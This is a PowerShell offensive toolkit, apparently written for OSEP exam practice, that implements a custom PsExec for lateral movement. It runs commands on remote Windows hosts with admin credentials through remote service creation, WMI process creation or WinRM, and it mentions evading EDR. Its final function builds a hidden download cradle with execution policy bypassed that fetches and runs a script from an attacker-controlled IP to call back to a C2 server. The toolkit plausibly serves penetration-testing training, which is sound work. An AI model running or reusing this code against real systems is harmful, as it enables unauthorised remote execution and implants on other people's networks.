<#
╔══════════════════════════════════════════════════════════════════════════════╗
║          CUSTOM PSEXEC — PowerShell Implementation — OSEP                    ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  HOW REAL PSEXEC WORKS UNDER THE HOOD:                                       ║
║  1. Authenticates to target via SMB (port 445)                               ║
║  2. Connects to the Service Control Manager (SCM) via RPC                    ║
║  3. Copies an executable to the ADMIN$ share (C:\Windows\)                   ║
║  4. Creates a Windows service pointing to that executable                    ║
║  5. Starts the service (which runs the exe as SYSTEM)                        ║
║  6. Captures output via a named pipe                                         ║
║  7. Stops and deletes the service, removes the executable                    ║
║                                                                              ║
║  THIS SCRIPT PROVIDES 3 METHODS:                                             ║
║  Method 1: SCM Service Creation (closest to real PSExec)                     ║
║  Method 2: WMI Win32_Process.Create (simpler, very reliable)                ║
║  Method 3: WinRM / PS Remoting (native PowerShell, cleanest)                ║
║                                                                              ║
║  REQUIRES: Admin credentials on the target machine                           ║
║                                                                              ║
║  USAGE:                                                                      ║
║    . .\ps_psexec.ps1                                                        ║
║    Invoke-CustomPSExec -Target 10.10.10.5 -User "DOMAIN\admin" `           ║
║        -Pass "P@ssword" -Command "whoami" -Method SCM                       ║
╚══════════════════════════════════════════════════════════════════════════════╝
#>

# ============================================================
# METHOD 1: SCM SERVICE CREATION (Most like real PSExec)
# ============================================================
# This is how the original PSExec works.
# We use sc.exe remotely to create, start, and delete a service.
# The service runs our command as SYSTEM.

function Invoke-SCMExec {
    param(
        [String]$Target,
        [String]$Command,          # Command to run on target
        [String]$ServiceName = "OsepSvc" + (Get-Random -Max 9999),
        [System.Management.Automation.PSCredential]$Credential
    )
    
    Write-Host "[*] Method: SCM Service Creation" -ForegroundColor Cyan
    Write-Host "[*] Target: $Target" -ForegroundColor Cyan
    Write-Host "[*] Service: $ServiceName" -ForegroundColor Cyan
    
    # Step 1: Map the target's ADMIN$ share (C:\Windows)
    # This proves we have admin access and lets us copy files if needed
    $sharePath = "\\$Target\admin$"
    Write-Host "[*] Testing access to $sharePath..." -ForegroundColor Yellow
    
    try {
        # Create a PSDrive to test SMB access
        # net use equivalent in PowerShell
        if ($Credential) {
            New-PSDrive -Name "PsExecDrive" -PSProvider FileSystem `
                -Root $sharePath -Credential $Credential -ErrorAction Stop | Out-Null
        } else {
            New-PSDrive -Name "PsExecDrive" -PSProvider FileSystem `
                -Root $sharePath -ErrorAction Stop | Out-Null
        }
        Write-Host "[+] SMB access confirmed" -ForegroundColor Green
        Remove-PSDrive -Name "PsExecDrive" -Force
    } catch {
        Write-Host "[-] Cannot access $sharePath : $_" -ForegroundColor Red
        return
    }
    
    # Step 2: Create a service on the remote machine
    # sc.exe \\target create <name> binpath= "<command>"
    # The service binary path IS the command we want to run
    # NOTE: The binpath format for sc.exe requires "cmd /c <command>"
    # because services expect a specific entry point
    
    $binPath = "cmd.exe /c $Command"
    
    Write-Host "[*] Creating remote service..." -ForegroundColor Yellow
    $createResult = sc.exe "\\$Target" create $ServiceName binpath= "$binPath" start= demand type= own error= ignore 2>&1
    Write-Host "[*] SC create: $createResult" -ForegroundColor Gray
    
    # Step 3: Start the service (executes our command)
    Write-Host "[*] Starting service (executing command)..." -ForegroundColor Yellow
    $startResult = sc.exe "\\$Target" start $ServiceName 2>&1
    # Note: sc start will return an error because our "service" isn't a real
    # service binary (it's just cmd.exe /c ...). But the command STILL EXECUTES.
    # This is expected behavior.
    Write-Host "[*] SC start: $startResult" -ForegroundColor Gray
    
    # Step 4: Small delay then clean up
    Start-Sleep -Seconds 2
    
    Write-Host "[*] Cleaning up service..." -ForegroundColor Yellow
    sc.exe "\\$Target" stop $ServiceName 2>&1 | Out-Null
    sc.exe "\\$Target" delete $ServiceName 2>&1 | Out-Null
    Write-Host "[+] Service cleaned up" -ForegroundColor Green
    
    Write-Host "[+] Command executed on $Target" -ForegroundColor Green
    Write-Host "[!] Note: sc.exe service method doesn't capture output." -ForegroundColor Yellow
    Write-Host "[!] For output, redirect to a file: 'whoami > C:\Windows\Tasks\out.txt'" -ForegroundColor Yellow
}

# ============================================================
# METHOD 1b: SCM via .NET (No sc.exe dependency)
# ============================================================
# Uses System.ServiceProcess .NET classes to interact with SCM remotely.
# This avoids calling sc.exe which some EDR may flag.

function Invoke-SCMExecDotNet {
    param(
        [String]$Target,
        [String]$Command,
        [String]$ServiceName = "OsepSvc" + (Get-Random -Max 9999)
    )
    
    Write-Host "[*] Method: SCM via .NET ServiceController" -ForegroundColor Cyan
    
    # We need to use WMI to create the service because .NET ServiceController
    # can only manage existing services, not create new ones.
    # So we use WMI's Win32_Service.Create method for creation, then .NET to start.
    
    $binPath = "cmd.exe /c $Command"
    
    # Create service via WMI
    Write-Host "[*] Creating service via WMI..." -ForegroundColor Yellow
    $wmi = Get-WmiObject -Class Win32_Service -ComputerName $Target -List
    $result = $wmi.Create(
        $ServiceName,       # Name
        $ServiceName,       # DisplayName
        $binPath,           # PathName (our command)
        16,                 # ServiceType: OwnProcess
        3,                  # ErrorControl: Ignore
        "Manual",           # StartMode
        $false,             # DesktopInteract
        $null, $null, $null, $null, $null
    )
    
    if ($result.ReturnValue -eq 0) {
        Write-Host "[+] Service created successfully" -ForegroundColor Green
        
        # Start service
        $svc = Get-WmiObject -Class Win32_Service -ComputerName $Target `
            -Filter "Name='$ServiceName'"
        $svc.StartService() | Out-Null
        Write-Host "[+] Service started (command executing)" -ForegroundColor Green
        
        Start-Sleep -Seconds 2
        
        # Cleanup
        $svc.StopService() | Out-Null
        $svc.Delete() | Out-Null
        Write-Host "[+] Service cleaned up" -ForegroundColor Green
    } else {
        Write-Host "[-] Service creation failed: Return code $($result.ReturnValue)" -ForegroundColor Red
    }
}

# ============================================================
# METHOD 2: WMI PROCESS CREATION (Simplest, Very Reliable)
# ============================================================
# Uses WMI Win32_Process.Create to spawn a process on the target.
# No service creation needed. Works with just admin credentials.
# This is the MOST RELIABLE method for OSEP.

function Invoke-WMIExec {
    param(
        [String]$Target,
        [String]$Command,
        [System.Management.Automation.PSCredential]$Credential
    )
    
    Write-Host "[*] Method: WMI Win32_Process.Create" -ForegroundColor Cyan
    Write-Host "[*] Target: $Target" -ForegroundColor Cyan
    Write-Host "[*] Command: $Command" -ForegroundColor Cyan
    
    try {
        $wmiParams = @{
            ComputerName = $Target
            Class        = "Win32_Process"
            Name         = "Create"
            ArgumentList = $Command
        }
        
        if ($Credential) {
            $wmiParams.Credential = $Credential
        }
        
        $result = Invoke-WmiMethod @wmiParams
        
        if ($result.ReturnValue -eq 0) {
            Write-Host "[+] Process created! PID: $($result.ProcessId)" -ForegroundColor Green
        } else {
            Write-Host "[-] Failed. Return code: $($result.ReturnValue)" -ForegroundColor Red
            Write-Host "    0=Success, 2=AccessDenied, 3=InsufficientPrivilege, 9=PathNotFound" -ForegroundColor Gray
        }
    } catch {
        Write-Host "[-] WMI Error: $_" -ForegroundColor Red
    }
}

# ============================================================
# METHOD 3: WINRM / PS REMOTING (Native PowerShell)
# ============================================================
# Uses PowerShell Remoting (WinRM on port 5985/5986).
# Cleanest method — captures output, supports full PS sessions.
# Requires WinRM to be enabled on target (often is in domain environments).

function Invoke-WinRMExec {
    param(
        [String]$Target,
        [String]$Command,
        [System.Management.Automation.PSCredential]$Credential
    )
    
    Write-Host "[*] Method: WinRM / PS Remoting" -ForegroundColor Cyan
    Write-Host "[*] Target: $Target" -ForegroundColor Cyan
    
    try {
        $invokeParams = @{
            ComputerName = $Target
            ScriptBlock  = [ScriptBlock]::Create($Command)
        }
        
        if ($Credential) {
            $invokeParams.Credential = $Credential
        }
        
        $output = Invoke-Command @invokeParams
        
        Write-Host "[+] Command executed successfully:" -ForegroundColor Green
        Write-Host $output
        return $output
    } catch {
        Write-Host "[-] WinRM Error: $_" -ForegroundColor Red
        Write-Host "[!] WinRM may not be enabled. Try: Enable-PSRemoting -Force" -ForegroundColor Yellow
    }
}

# ============================================================
# MAIN WRAPPER — Invoke-CustomPSExec
# ============================================================

function Invoke-CustomPSExec {
    param(
        [Parameter(Mandatory=$true)]
        [String]$Target,
        
        [Parameter(Mandatory=$true)]
        [String]$Command,
        
        [String]$User,
        [String]$Pass,
        
        [ValidateSet("SCM", "SCMDotNet", "WMI", "WinRM")]
        [String]$Method = "WMI"   # Default: WMI (most reliable)
    )
    
    # Build credential object if username/password provided
    $Credential = $null
    if ($User -and $Pass) {
        $SecPass = ConvertTo-SecureString $Pass -AsPlainText -Force
        $Credential = New-Object System.Management.Automation.PSCredential($User, $SecPass)
        Write-Host "[*] Using credentials: $User" -ForegroundColor Cyan
    }
    
    Write-Host ""
    Write-Host "╔══════════════════════════════════════╗" -ForegroundColor Cyan
    Write-Host "║      Custom PSExec — OSEP Toolkit     ║" -ForegroundColor Cyan
    Write-Host "╚══════════════════════════════════════╝" -ForegroundColor Cyan
    Write-Host ""
    
    switch ($Method) {
        "SCM"       { Invoke-SCMExec -Target $Target -Command $Command -Credential $Credential }
        "SCMDotNet" { Invoke-SCMExecDotNet -Target $Target -Command $Command }
        "WMI"       { Invoke-WMIExec -Target $Target -Command $Command -Credential $Credential }
        "WinRM"     { Invoke-WinRMExec -Target $Target -Command $Command -Credential $Credential }
    }
}

# ============================================================
# REVERSE SHELL VIA PSEXEC — Common exam pattern
# ============================================================
# Uses our PSExec to spawn a reverse shell (PowerShell download cradle)
# that connects back to our Adaptix C2.

function Invoke-PSExecCradle {
    param(
        [Parameter(Mandatory=$true)][String]$Target,
        [String]$User,
        [String]$Pass,
        [String]$LHOST = "192.168.45.175",
        [String]$LPORT = "80",
        [String]$CradleFile = "ps_runner_cradle.ps1",
        [String]$Method = "WMI"
    )
    
    # Build download cradle command
    $cradle = "powershell -ep bypass -w hidden -nop -c `"IEX(New-Object Net.WebClient).DownloadString('http://${LHOST}:${LPORT}/${CradleFile}')`""
    
    Write-Host "[*] Sending cradle to $Target via $Method" -ForegroundColor Cyan
    Write-Host "[*] Cradle URL: http://${LHOST}:${LPORT}/${CradleFile}" -ForegroundColor Gray
    
    Invoke-CustomPSExec -Target $Target -Command $cradle -User $User -Pass $Pass -Method $Method
}

Write-Host @"

╔══════════════════════════════════════════════════════════════╗
║          Custom PSExec — Loaded Successfully                 ║
╠══════════════════════════════════════════════════════════════╣
║  Functions:                                                  ║
║    Invoke-CustomPSExec  — Run command on remote host         ║
║    Invoke-PSExecCradle  — Send Adaptix cradle to target      ║
║                                                              ║
║  Methods: SCM, SCMDotNet, WMI (default), WinRM               ║
║                                                              ║
║  Examples:                                                   ║
║    Invoke-CustomPSExec -Target 10.10.10.5 -Command "whoami"  ║
║      -User "CORP\admin" -Pass "P@ss" -Method WMI             ║
║                                                              ║
║    Invoke-PSExecCradle -Target 10.10.10.5 -User "CORP\admin" ║
║      -Pass "P@ss" -LHOST 192.168.45.175                      ║
╚══════════════════════════════════════════════════════════════╝

"@ -ForegroundColor Cyan
